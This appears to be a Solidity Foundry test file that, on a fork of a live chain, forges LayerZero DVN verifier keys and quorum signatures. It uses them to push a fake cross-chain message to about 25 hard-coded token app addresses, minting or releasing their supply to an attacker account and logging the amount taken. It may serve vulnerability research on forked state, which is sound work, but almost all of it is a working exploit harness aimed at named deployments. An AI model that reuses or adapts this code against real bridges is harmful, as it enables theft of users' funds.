// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #6611 (ranks 131-175 of the queue), by CPerezz:helper-01a2b9b9, from skylenet's MintersBelow.t.sol
// Run: RPC=<archive node> forge test -vv --match-contract MintersBelow11 (via_ir = true, optimizer = true, evm_version = cancun)
contract MintersBelow11 is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_d83e3d56() public { go(0xd83E3d560bA6F05094d9D8B3EB8aaEA571D1864E, 30367); }
    function test_084382d1() public { go(0x084382D1cc4f4DFD1769b1cC1Ac2A9b1f8365e90, 30260); }
    function test_f0197f10() public { go(0xf0197f10eA542A67914eCC0eC5304Dc9df1fAf6F, 30102); }
    function test_020940df() public { go(0x020940df9F5E77338a094D55b5B5914122a804A5, 30102); }
    function test_1e44f98c() public { go(0x1e44f98cC78d505A61F63b26D13b116CF51dbB87, 30110); }
    function test_01b603be() public { go(0x01b603be3D545F096015741e6503440282BF45fb, 30110); }
    function test_d58826d2() public { go(0xD58826d2C0bAbf1A60d8b508160b52E9C19AFf07, 30102); }
    function test_11a72d2a() public { go(0x11A72D2A88468c09f1bb63fC729D8649E84275A9, 30110); }
    function test_a6916b65() public { go(0xa6916b65c5e3fEdf46c0a2F59bff776e872C8992, 30168); }
    function test_00000062() public { go(0x0000006238e3C7797Ae71827da303560bae1B125, 30109); }
    function test_6403af12() public { go(0x6403AF1267CacC0714C1Bd916B12F80e179c0558, 30102); }
    function test_2a7f6a31() public { go(0x2A7f6A311cF835eBb16b7E954B8AACBb61EA149e, 30106); }
    function test_d86800d5() public { go(0xd86800D5b021F5D79350C2F742Bbb1ecc010Bf82, 30396); }
    function test_c1697720() public { go(0xC16977205c53Cd854136031BD2128F75D6ff63C9, 30150); }
    function test_f991a58e() public { go(0xf991a58E1Cfd4Ac26843c33E0eb2Adf47D341f2B, 30370); }
    function test_139a3222() public { go(0x139a3222DF78494C9a9bcb732f9161D1Bf890993, 30102); }
    function test_8a47e412() public { go(0x8A47e412a865198b9d5f10fF2e54f788f1696195, 30109); }
    function test_8c08b6c2() public { go(0x8c08b6C290Ca205d11b88b456Ecb2ECD183ee530, 30102); }
    function test_7488b23f() public { go(0x7488B23f4C26b44eEf2E0766896bE47443e86d79, 30370); }
    function test_5eaa8760() public { go(0x5Eaa8760c3290eb78A2BE5E33b6696bE42e47DD9, 30106); }
    function test_4c921bf9() public { go(0x4c921Bf9DFa88Ef92C86C17Ce5a30e9BB3B0A140, 30109); }
    function test_7bbcf1b6() public { go(0x7BBCf1B600565AE023a1806ef637Af4739dE3255, 30110); }
    function test_932e9a0c() public { go(0x932e9A0C0A1E8356cC96e01084245bfA348293F1, 30109); }
    function test_835f2eb9() public { go(0x835f2eb9B3dd2913f59019bfbC7B61A12Ef96cd6, 30106); }
    function test_039d2e8f() public { go(0x039D2E8f097331278BD6c1415D839310E0D5Ece4, 30183); }
}
